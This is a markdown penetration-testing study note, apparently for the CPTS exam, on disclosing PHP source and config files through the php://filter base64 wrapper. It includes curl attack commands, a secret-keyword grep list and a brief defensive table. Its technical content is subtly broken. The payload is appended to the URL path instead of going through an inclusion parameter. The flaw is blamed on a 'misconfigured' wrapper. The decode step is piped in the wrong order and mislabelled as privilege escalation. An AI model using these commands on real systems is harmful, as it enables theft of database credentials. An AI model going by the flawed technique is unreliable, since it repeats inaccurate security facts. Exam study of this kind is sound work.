```markdown
---
tags:
  - cpts
  - penetration-testing
  - php-filters-source-code-disclosure
date: "2023-11-07"
status: complete
difficulty: intermediate
---

# PHP Filters - Source Code Disclosure (php://filter/read=convert.base64-encode/resource=config)

> **🎯 Objective:** Understand and exploit the PHP filter stream wrapper to disclose source code.

---

## 📋 Overview

PHP filters can be used to manipulate data streams in various ways, including encoding and decoding. One common technique is using `php://filter` to read a file through a base64 encoder before outputting it, which can be exploited for source code disclosure.

**Key Concepts:**
- PHP filter stream wrapper
- Base64 encoding
- Source code disclosure

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl http://<TARGET_IP>/config.php
curl http://<TARGET_IP>/phpinfo.php
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `config.php` / `wp-config.php` | Contains database credentials and other sensitive information |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Source code disclosure via php://filter | Information leakage | High |

### Misconfiguration Checklist
- [ ] PHP filter stream wrapper misconfigured to allow base64 encoding of sensitive files.
- [ ] Lack of proper file permissions and access controls on sensitive configuration files.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Source Code Disclosure via php://filter
```bash
curl http://<TARGET_IP>/php://filter/read=convert.base64-encode/resource=config.php
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
grep -i 'db_password' config.php | base64 --decode
```

### Persistence & Lateral Movement
N/A

---

## 🗺️ Exam Mental Model

```text
PHP Filters -> php://filter/read=convert.base64-encode/resource=<file> -> Source Code Disclosure
```

> [!SUCCESS] PHP Filter Rule of Thumb
> Use `php://filter` with base64 encoding to read and decode sensitive files.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Source code disclosure via php://filter | Monitor web server logs for unusual requests involving php://filter | Restrict access to PHP filter stream wrapper or disable it if not needed |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. The `php://filter` can be used to encode and decode data streams.
> 2. Misconfiguration of the PHP filter stream wrapper can lead to source code disclosure.
> 3. Always secure sensitive configuration files with proper permissions.

---

## 🔗 Related Topics

- [[PHP Security]]
- [[Web Application Vulnerabilities]]
- [[Source Code Disclosure]]

---

## 🧪 Practice

- [ ] HTB Room: PHP Filters
- [ ] CTF Challenge: Source Code Leak
- [ ] Reproduce exploit manually without tools
```

This structured markdown document covers the theoretical and practical aspects of exploiting PHP filters for source code disclosure, providing a comprehensive guide for exam preparation.